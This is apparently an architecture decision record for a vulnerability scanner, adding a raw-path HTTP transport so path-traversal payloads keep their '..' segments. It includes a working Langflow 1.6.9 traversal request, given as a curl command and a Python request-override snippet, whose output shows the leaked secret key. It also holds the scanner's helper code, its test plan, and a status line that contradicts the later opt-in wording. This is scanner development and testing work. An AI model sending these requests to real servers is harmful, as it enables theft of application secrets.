# ADR-076 -- Raw-path HTTP transport (preserve `..` and `.` on the wire)

**Status:** Accepted (2026-12-14). CLI default-on from 2026-12-15 (D-78 A). `--raw-path` / `--no-raw-path`. Addresses
the transport-layer wall recorded in ADR-074 Measurement Amendment 3:
`requests`/`urllib3` normalizes `..` and `.` path segments before the
HTTP request leaves the client, so `/a/../b` is rewritten to `/b`
client-side and never reaches the sink.

**Date:** 2026-12-14
**Defects:** D-77 / BL-57.
**Related:** ADR-073 (consume-trailing-path-placeholders, orthogonal
transport flag), ADR-069 (raw-separator path payloads), ADR-074/075
(private-file-read oracle), `src/janissary/engine/scanner.py`
(`_dispatch_verb` is the integration site),
`benchmark/real_apps/slices.json` (the Langflow slice).

## Context

With D-68..D-76 landed, the scanner emits the exact PoC URL for
CVE-2026-33497 in path mode: `_build_path_url` returns
`http://host/api/v1/files/profile_pictures/../secret_key`. But when
that URL is passed to `session.get(url)`, `requests.PreparedRequest`
normalizes it during `prepare_url` -- via `urllib3.util.url.parse_url`
and the `requote_uri` chain -- and the actual URL sent on the wire is
`http://host/api/v1/files/secret_key`. The `..` is consumed by the
`profile_pictures/` segment client-side; the vulnerable route is never
reached.

Verified empirically against Langflow 1.6.9:

```python
>>> s = requests.Session()
>>> r = s.get("http://localhost:7869/api/v1/files/profile_pictures/../secret_key")
>>> r.url
'http://localhost:7869/api/v1/files/secret_key'
>>> r.text[:30]
'<!doctype html>'
```

`curl --path-as-is` preserves the segments and reaches the 43-byte
secret:

```
$ curl --path-as-is http://localhost:7869/api/v1/files/profile_pictures/../secret_key
yR_GXGFeUtl0SlgdUvsNNojxX-hx0TLAx9qdSMyGgzw
```

A Python equivalent exists and is small: after `session.prepare_request(Request(method, raw_url))`, overwriting `prepared.url` with the raw URL and calling `session.send(prepared)` bypasses the `prepare_url` normalization. The TCP write carries the literal path. Verified against Langflow 1.6.9:

```python
>>> p = s.prepare_request(Request('GET', raw_url))
>>> p.url = raw_url  # bypass prepare_url normalization
>>> r = s.send(p, allow_redirects=False)
>>> r.status_code, len(r.text), r.text[:30]
(200, 43, 'puYseIsAye4NMZe97gEOxu4e-4NT6pspf7A--DKI4KY')
```

## Decision

1. **New opt-in flag `--raw-path`**, off by default. Independent of
   `--raw-separator-path` (ADR-069) and
   `--consume-trailing-path-placeholders` (ADR-073) -- each may be set
   alone. Recommended together as a preset for path-traversal payload
   families. Flag off: behavior is unchanged.

2. **Mechanism: prepare + overwrite + send.** In `_dispatch_verb`, when
   `self.raw_path` is on, build the request via a helper:

   ```python
   def _send_raw(self, verb, url, **kwargs):
       req = requests.Request(verb, url, **_request_kwargs(kwargs))
       prepared = self.session.prepare_request(req)
       prepared.url = url  # bypass prepare_url's .. and . normalization
       return self.session.send(
           prepared,
           timeout=kwargs.get("timeout"),
           allow_redirects=kwargs.get("allow_redirects", True),
           proxies=kwargs.get("proxies"),
           verify=kwargs.get("verify", True),
       )
   ```

   Call it instead of `session.get/post/request` on every verb branch
   when `raw_path` is on. Flag off: the existing `session.get(...)`
   path is used unchanged.

3. **Scope.** Applies to **all** request emissions when the flag is on,
   including baseline, preflight, payload, control, and repeat probes.
   Baselines must be collected with the same transport the payload uses
   or they are not comparable. A mixed-transport baseline would silently
   compare 1142-byte SPA (prepared.url-normalized baseline) with 43-byte
   secret (raw-path payload) and the shape divergence would be real but
   meaningless.

4. **URL constructor side.** `_build_path_url` continues to emit the
   raw URL containing `..` -- it already does so correctly (confirmed in
   ADR-074 am.3). This ADR adds only the transport-layer preservation.

5. **Redirect policy.** `allow_redirects` is honored exactly as today;
   redirect URLs computed from the response's `Location` header are
   subject to the same prepare_url normalization unless the caller
   re-applies the raw-path overwrite. Scope limit: raw-path preservation
   applies to the *initial* request only; redirect-chain URLs are a
   separate decision deferred to a future ADR if needed. The PoC does
   not redirect (200 direct).

6. **`_observe_emission` (ADR-053 wire-truth audit).** The audit compares
   the URL meant (passed to the dispatcher) with the URL sent on the
   wire (`response.request.url`). With raw-path on, both are the raw
   URL, so the audit finding changes from "normalization drift" to "no
   drift". The audit remains correct.

7. **Scope limit: the fix preserves what `_build_path_url` emits, not
   arbitrary user input.** The flag does not try to decode or
   round-trip user-supplied URLs; a target URL containing `..` typed by
   the operator passes through verbatim, same as before. The fix is
   about *preventing library-side rewriting*, not about introducing a
   new URL grammar.

## Alternatives considered

- **Custom `HTTPAdapter` subclass overriding `get_connection`.** More
  invasive; requires reimplementing part of urllib3's connection
  path. Rejected: the prepare+overwrite approach is a 10-line helper
  with no library-internal coupling.
- **Monkey-patch `urllib3.util.url.parse_url`.** Rejected: process-
  wide, would affect any caller that imports `requests`, violates
  separation.
- **Switch to `httpx` or raw `http.client`.** Rejected: large transport
  swap for a localized normalization issue; introduces its own
  normalization rules. The scanner's session, adapters, pacer and WAF
  detector all depend on the `requests` API.
- **Always on when `--consume-trailing-path-placeholders` is on.**
  Rejected: ADR-073 Decision 6 explicitly keeps the flags
  independent; coupling them would surprise operators who use the
  consume flag against targets that already serve literal `..` as part
  of their route.
- **Emit `%2E%2E` instead of `..`.** Rejected: a different exploit
  shape with different server-side semantics. Frameworks that decode
  `%2E%2E` before routing resolve this to the same `..` segment;
  frameworks that don't decode treat it as a literal filename. The
  operator should choose; this ADR does not conflate them.

## Consequences

- D-77 gets an implementation of record. The scanner can send
  `/profile_pictures/../secret_key` verbatim when the flag is on; the
  oracle (D-75/D-76) sees the real response body.
- The Langflow 1.6.9 slice is **finally measurable** with the full
  stack (`--raw-separator-path --consume-trailing-path-placeholders
  --raw-path --private-file-read-oracle`). The result goes into
  ADR-074 Measurement Amendment 4 and settles ADR-069's default-on
  gate. If recall clears 1 on 1.6.9 **and** the 1.9.0 hardened pin
  holds the false-candidate ceiling, ADR-069 may be promoted to
  default-on; otherwise the opt-in status stands.
- No default behavior change. Flag off: byte-identical requests, exit-
  code-identical scans.
- One request path gains a function call; one path loses it. Net cost
  on a typical scan: a few microseconds per request. No change to the
  pacer or the request budget.

## Falsifier tests

1. **Flag off: byte-identical requests.** A scan with `--raw-path` off
   produces the same request stream as a scan with the flag never
   added. Verified by capturing `response.request.url` for every call
   via a stubbed adapter.
2. **Flag on: `..` preserved on the wire.** With flag on,
   `_dispatch_verb("GET", "http://h/a/../b")` arrives at the stub
   session with `prepared.url == "http://h/a/../b"` (not `/b`).
3. **Flag on: `.` preserved on the wire.** Same, for a single-dot
   segment `/a/./b` -- the request arrives verbatim.
4. **Flag on: query and fragment unaffected.** A raw-path request to
   `/a/../b?q=1#f` preserves both the raw path and the query/fragment
   exactly as given.
5. **Flag on: baseline uses raw-path too.** `collect_baseline` with
   flag on sends raw-path baseline requests; the verified log of
   baseline URLs does not show library normalization.
6. **Flag on: redirects honored.** When `allow_redirects=True` and the
   server returns a 302, the follow-up uses the Location header as
   today; this ADR explicitly does **not** re-apply the raw-path
   overwrite to redirect targets.
7. **CLI parse.** `--raw-path` sets the Scanner attribute `True`;
   absent, it is `False`.
8. **Integration: Langflow 1.6.9 live.** With
   `--raw-separator-path --consume-trailing-path-placeholders
   --raw-path --private-file-read-oracle --path-fill folder_name=Space
   --path-fill file_name=046-rocket.svg`, the scan reports **>= 1
   finding** of type `pathtraver_private_file_oracle` on the Langflow
   1.6.9 vulnerable pin. Recorded as ADR-074 Measurement Amendment 4.
   Not a unit test; the slice remeasurement in the follow-up docs PR
   is the acceptance check.

Tests 1-7 are unit tests that stub the session and assert on
`prepared.url` and the call log. Test 8 is the live acceptance.

## Amendment -- F8 passed + default-on eligibility (2026-12-15)

**F8 passed.** The full-stack Langflow 1.6.9 scan with
`--raw-path --raw-separator-path --consume-trailing-path-placeholders
--private-file-read-oracle --path-fill folder_name=Space --path-fill
file_name=046-rocket.svg` reported 1 finding of type
`pathtraver_private_file_oracle` (F-001 CRITICAL, length 43,
content-type text/plain). Recorded in ADR-074 Measurement Amendment
4 at commit 444fe5c on main. The transport fix works on a real
target.

**Default-on eligibility.** The 1.9.0 hardened-pin ceiling held (0
verified, 0 candidates) under the same stack, so `--raw-path` is
eligible for default-on promotion alongside ADR-069 and ADR-073 --
the three flags only make sense together.

**Promotion deferred to follow-up** (D-78 / BL-58). The flag stays
opt-in in the meantime.
